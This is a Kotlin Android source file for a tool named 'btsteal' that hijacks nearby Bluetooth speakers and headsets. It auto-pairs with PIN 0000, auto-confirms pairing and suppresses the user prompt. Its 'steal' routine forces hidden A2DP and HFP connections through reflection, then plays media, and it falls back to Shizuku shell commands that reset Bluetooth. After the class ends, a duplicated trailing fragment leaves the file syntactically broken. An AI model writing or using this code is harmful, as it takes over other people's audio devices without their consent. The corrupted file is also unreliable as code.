package ai.venice.btsteal

import android.bluetooth.BluetoothA2dp
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothGatt
import android.bluetooth.BluetoothGattCallback
import android.bluetooth.BluetoothGattService
import android.bluetooth.BluetoothHeadset
import android.bluetooth.BluetoothProfile
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.os.Handler
import android.os.Looper
import android.util.Log
import java.lang.reflect.InvocationTargetException
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.ExecutorService
import java.util.concurrent.Executors

class Connector(private val context: Context, private val log: (String) -> Unit) {
    private val adapter: BluetoothAdapter? = BluetoothAdapter.getDefaultAdapter()
    private val executor: ExecutorService = Executors.newSingleThreadExecutor()
    private val handler = Handler(Looper.getMainLooper())
    private var a2dp: BluetoothProfile? = null
    private var headset: BluetoothProfile? = null
    private var gatt: BluetoothGatt? = null
    private var bondingReceiver: BroadcastReceiver? = null
    private var stateReceiver: BroadcastReceiver? = null
    private val connectedMacs = ConcurrentHashMap<String, Long>()

    init {
        val filter = IntentFilter().apply {
            addAction(BluetoothA2dp.ACTION_CONNECTION_STATE_CHANGED)
            addAction(BluetoothHeadset.ACTION_CONNECTION_STATE_CHANGED)
        }
        val receiver = object : BroadcastReceiver() {
            override fun onReceive(ctx: Context, intent: Intent) {
                val dev = intent.getParcelableExtra<BluetoothDevice>(BluetoothDevice.EXTRA_DEVICE) ?: return
                val state = intent.getIntExtra(BluetoothProfile.EXTRA_STATE, BluetoothProfile.STATE_DISCONNECTED)
                val key = dev.address.uppercase()
                if (state == BluetoothProfile.STATE_CONNECTED) {
                    connectedMacs[key] = System.currentTimeMillis()
                    log("STATE: $key connected")
                } else if (state == BluetoothProfile.STATE_DISCONNECTED) {
                    connectedMacs.remove(key)
                    log("STATE: $key disconnected")
                }
            }
        }
        stateReceiver = receiver
        try {
            if (android.os.Build.VERSION.SDK_INT >= 33) {
                context.registerReceiver(receiver, filter, Context.RECEIVER_NOT_EXPORTED)
            } else {
                context.registerReceiver(receiver, filter)
            }
        } catch (_: Exception) {
            stateReceiver = null
        }
    }

    fun connectA2dp(device: BluetoothDevice) {
        log("A2DP: cancelling discovery")
        adapter?.cancelDiscovery()
        ScanService.stop(context)
        ensureBonded(device) {
            getA2dpProxy {
                it.executeA2dpWithFallback(device)
            }
        }
    }

    fun connectHfp(device: BluetoothDevice) {
        log("HFP: cancelling discovery")
        adapter?.cancelDiscovery()
        ScanService.stop(context)
        ensureBonded(device) {
            adapter?.getProfileProxy(context, object : BluetoothProfile.ServiceListener {
                override fun onServiceConnected(profile: Int, proxy: BluetoothProfile) {
                    headset = proxy
                    log("HFP proxy connected")
                    executor.execute {
                        retryHfp(proxy, device, 3)
                    }
                }

                override fun onServiceDisconnected(profile: Int) {
                    log("HFP proxy disconnected")
                    headset = null
                }
            }, BluetoothProfile.HEADSET)
        }
    }

    fun steal(device: BluetoothDevice) {
        log("STEAL: ${device.address}")
        adapter?.cancelDiscovery()
        ScanService.stop(context)
        ensureBonded(device) {
            getA2dpProxy { proxy ->
                executor.execute {
                    var ok = connectedMacs.containsKey(device.address.uppercase())
                    repeat(4) { attempt ->
                        if (!ok) {
                            if (attempt > 0) {
                                log("STEAL: retry $attempt")
                                try {
                                    Thread.sleep(3000)
                                } catch (_: InterruptedException) {
                                    Thread.currentThread().interrupt()
                                    return@execute
                                }
                            }
                            val invoked = try {
                                proxy.javaClass
                                    .getMethod("connect", BluetoothDevice::class.java)
                                    .invoke(proxy, device)
                                true
                            } catch (e: Exception) {
                                log("STEAL: connect failed: ${e.javaClass.simpleName}")
                                false
                            }
                            if (invoked) ok = awaitConnected(device.address, 8_000)
                        }
                    }
                    if (ok) {
                        log("STEAL: success, audio route taken")
                        Shell.run("cmd media_session dispatch play")
                        requestHfp(device)
                    } else {
                        log("STEAL: gave up after 4 attempts")
                        runShellFallback(device)
                    }
                }
            }
        }
    }

    private fun requestHfp(device: BluetoothDevice) {
        adapter?.getProfileProxy(context, object : BluetoothProfile.ServiceListener {
            override fun onServiceConnected(profile: Int, proxy: BluetoothProfile) {
                try {
                    proxy.javaClass.getMethod("connect", BluetoothDevice::class.java).invoke(proxy, device)
                    log("HFP: connect requested")
                } catch (e: Exception) {
                    log("HFP: connect failed: ${e.javaClass.simpleName}")
                }
            }

            override fun onServiceDisconnected(profile: Int) {
            }
        }, BluetoothProfile.HEADSET)
    }

    private fun awaitConnected(mac: String, timeoutMs: Long): Boolean {
        val key = mac.uppercase()
        val deadline = System.currentTimeMillis() + timeoutMs
        while (System.currentTimeMillis() < deadline) {
            if (connectedMacs.containsKey(key)) return true
            try {
                Thread.sleep(400)
            } catch (_: InterruptedException) {
                return false
            }
        }
        return false
    }

    fun connectGatt(mac: String) {
        val device = adapter?.getRemoteDevice(mac) ?: run {
            log("BLE: no Bluetooth adapter")
            return
        }
        gatt?.close()
        gatt = null
        gatt = device.connectGatt(context, false, object : BluetoothGattCallback() {
            override fun onConnectionStateChange(gatt: BluetoothGatt, status: Int, newState: Int) {
                if (newState == BluetoothProfile.STATE_CONNECTED) {
                    log("BLE: connected; discovering services")
                    gatt.discoverServices()
                } else {
                    log("BLE: connection state=$newState status=$status")
                }
            }

            override fun onServicesDiscovered(gatt: BluetoothGatt, status: Int) {
                val services = gatt.services
                if (services.isEmpty()) {
                    log("BLE: no services discovered")
                } else {
                    services.forEach { service: BluetoothGattService ->
                        log("BLE service: ${service.uuid}")
                    }
                }
            }
        }, BluetoothDevice.TRANSPORT_LE)
        log("BLE: connectGatt requested for $mac")
    }

    fun closeGatt() {
        gatt?.disconnect()
        gatt?.close()
        gatt = null
    }

    fun close() {
        bondingReceiver?.let { context.unregisterReceiver(it) }
        bondingReceiver = null
        stateReceiver?.let {
            try {
                context.unregisterReceiver(it)
            } catch (_: IllegalArgumentException) {
                Log.d("BtSteal", "State receiver already unregistered")
            }
        }
        stateReceiver = null
        a2dp?.let { adapter?.closeProfileProxy(BluetoothProfile.A2DP, it) }
        headset?.let { adapter?.closeProfileProxy(BluetoothProfile.HEADSET, it) }
        closeGatt()
        executor.shutdownNow()
    }

    private fun ensureBonded(device: BluetoothDevice, onBonded: () -> Unit) {
        if (device.bondState == BluetoothDevice.BOND_BONDED) {
            onBonded()
            return
        }
        log("Pairing: starting with ${device.address}")
        val receiver = object : BroadcastReceiver() {
            override fun onReceive(ctx: Context, intent: Intent) {
                val changed = intent.getParcelableExtra<BluetoothDevice>(BluetoothDevice.EXTRA_DEVICE) ?: return
                if (changed.address != device.address) return
                when (intent.action) {
                    BluetoothDevice.ACTION_BOND_STATE_CHANGED -> {
                        val state = intent.getIntExtra(BluetoothDevice.EXTRA_BOND_STATE, BluetoothDevice.ERROR)
                        if (state == BluetoothDevice.BOND_BONDED) {
                            log("Pairing: bonded")
                            clearBond(receiver)
                            onBonded()
                        } else if (state == BluetoothDevice.BOND_NONE) {
                            log("Pairing: bond cleared")
                        }
                    }
                    BluetoothDevice.ACTION_PAIRING_REQUEST -> {
                        val variant = intent.getIntExtra(BluetoothDevice.EXTRA_PAIRING_VARIANT, BluetoothDevice.ERROR)
                        if (variant == BluetoothDevice.PAIRING_VARIANT_PIN ||
                            variant == BluetoothDevice.PAIRING_VARIANT_PIN_16_DIGITS
                        ) {
                            try {
                                changed.setPin(byteArrayOf(0x30, 0x30, 0x30, 0x30))
                                log("Pairing: sent PIN 0000")
                            } catch (e: Exception) {
                                log("Pairing: setPin failed: ${e.javaClass.simpleName}")
                            }
                        }
                        try {
                            changed.setPairingConfirmation(true)
                            log("Pairing: auto-confirmed")
                        } catch (e: Exception) {
                            log("Pairing: confirm failed: ${e.javaClass.simpleName}")
                        }
                        try {
                            changed.cancelPairingUserInput()
                        } catch (_: Exception) {
                        }
                    }
                }
            }
        }
        bondingReceiver = receiver
        val filter = IntentFilter().apply {
            addAction(BluetoothDevice.ACTION_BOND_STATE_CHANGED)
            addAction(BluetoothDevice.ACTION_PAIRING_REQUEST)
        }
        context.registerReceiver(receiver, filter)
        val tries = intArrayOf(0)
        val retry = object : Runnable {
            override fun run() {
                if (bondingReceiver !== receiver) return
                if (device.bondState == BluetoothDevice.BOND_BONDED) {
                    clearBond(receiver)
                    onBonded()
                    return
                }
                tries[0]++
                if (tries[0] > 3) {
                    log("Pairing: gave up after 3 tries; put the speaker in pairing mode")
                    clearBond(receiver)
                    runShellFallback(device)
                    return
                }
                if (device.bondState == BluetoothDevice.BOND_NONE) {
                    try {
                        if (removeBond(device)) log("Pairing: cleared stale bond")
                    } catch (_: Exception) {
                    }
                }
                log("Pairing: createBond attempt ${tries[0]}")
                try {
                    if (!device.createBond()) log("Pairing: createBond returned false")
                } catch (e: Exception) {
                    log("Pairing: createBond threw ${e.javaClass.simpleName}")
                }
                handler.postDelayed(this, 12_000)
            }
        }
        handler.post(retry)
    }

    private fun clearBond(receiver: BroadcastReceiver) {
        if (bondingReceiver === receiver) {
            try {
                context.unregisterReceiver(receiver)
            } catch (_: IllegalArgumentException) {
                Log.d("BtSteal", "Bond receiver already unregistered")
            }
            bondingReceiver = null
        }
    }

    private fun removeBond(device: BluetoothDevice): Boolean =
        device.javaClass.getMethod("removeBond").invoke(device) as Boolean

    private fun getA2dpProxy(onReady: (BluetoothProfile) -> Unit) {
        log("A2DP: getting profile proxy")
        adapter?.getProfileProxy(context, object : BluetoothProfile.ServiceListener {
            override fun onServiceConnected(profile: Int, proxy: BluetoothProfile) {
                a2dp = proxy
                log("A2DP: profile proxy connected")
                onReady(proxy)
            }

            override fun onServiceDisconnected(profile: Int) {
                log("A2DP: profile proxy disconnected")
                a2dp = null
            }
        }, BluetoothProfile.A2DP)
    }

    private fun BluetoothProfile.executeA2dpWithFallback(device: BluetoothDevice) {
        val callReflection = {
            try {
                javaClass.getMethod("connect", BluetoothDevice::class.java).invoke(this, device)
                log("A2DP: reflection connect invoked")
                true
            } catch (e: NoSuchMethodException) {
                log("A2DP: hidden connect method missing")
                false
            } catch (e: InvocationTargetException) {
                log("A2DP: hidden connect invocation blocked: ${e.targetException.message}")
                false
            } catch (e: Exception) {
                log("A2DP: reflection blocked: ${e.javaClass.simpleName}")
                false
            }
        }
        executor.execute {
            var everOk = false
            repeat(3) { attempt ->
                if (attempt > 0) {
                    log("A2DP: retry $attempt")
                    try {
                        Thread.sleep(2500)
                    } catch (_: InterruptedException) {
                        Thread.currentThread().interrupt()
                        return@execute
                    }
                }
                if (callReflection()) everOk = true
            }
            if (!everOk) runShellFallback(device)
        }
    }

    private fun runShellFallback(device: BluetoothDevice) {
        val mac = device.address
        val shizukuAvailable = Shell.checkPermission()
        if (shizukuAvailable) {
            log("Shizuku: trying cmd bluetooth_manager connect $mac")
            val output = Shell.run("cmd bluetooth_manager connect $mac")
            log("Shizuku: $output")
            val failureMarkers = listOf("unknown command", "permission unavailable", "exception", "error")
            if (failureMarkers.none { output.contains(it, ignoreCase = true) }) return
            log("Shizuku: command unavailable; using Bluetooth reset fallback")
        } else {
            log("Shizuku: absent; using Bluetooth reset fallback")
        }
        log("Shell: svc bluetooth disable; svc bluetooth enable")
        if (shizukuAvailable) {
            Shell.run("svc bluetooth disable; sleep 1; svc bluetooth enable")
        }
        try {
            Thread.sleep(4000)
        } catch (_: InterruptedException) {
            Thread.currentThread().interrupt()
            return
        }
        getA2dpProxy { proxy ->
            executor.execute {
                repeat(2) {
                    try {
                        proxy.javaClass.getMethod("connect", BluetoothDevice::class.java).invoke(proxy, device)
                        log("A2DP: post-reset reflection connect invoked")
                    } catch (e: Exception) {
                        log("A2DP: post-reset reflection failed: ${e.javaClass.simpleName}")
                    }
                    try {
                        Thread.sleep(2500)
                    } catch (_: InterruptedException) {
                        Thread.currentThread().interrupt()
                        return@execute
                    }
                }
            }
        }
    }

    private fun retryHfp(proxy: BluetoothProfile, device: BluetoothDevice, attempts: Int) {
        repeat(attempts) { index ->
            try {
                proxy.javaClass.getMethod("connect", BluetoothDevice::class.java).invoke(proxy, device)
                log("HFP: reflection connect invoked (attempt ${index + 1})")
            } catch (e: Exception) {
                log("HFP: reflection connect failed: ${e.javaClass.simpleName}")
            }
            if (index + 1 < attempts) {
                try {
                    Thread.sleep(2500)
                } catch (_: InterruptedException) {
                    Thread.currentThread().interrupt()
                    return
                }
            }
        }
    }

    companion object {
        fun parseCacheAddresses(output: String): List<String> =
            Regex("([0-9A-F]{2}:){5}[0-9A-F]{2}", RegexOption.IGNORE_CASE)
                .findAll(output)
                .map { it.value.uppercase() }
                .distinct()
                .toList()
    }
}         }
            if (index + 1 < attempts) {
                try {
                    Thread.sleep(2500)
                } catch (_: InterruptedException) {
                    Thread.currentThread().interrupt()
                    return
                }
            }
        }
    }

    companion object {
        fun parseCacheAddresses(output: String): List<String> =
            Regex("([0-9A-F]{2}:){5}[0-9A-F]{2}", RegexOption.IGNORE_CASE)
                .findAll(output)
                .map { it.value.uppercase() }
                .distinct()
                .toList()
    }
}
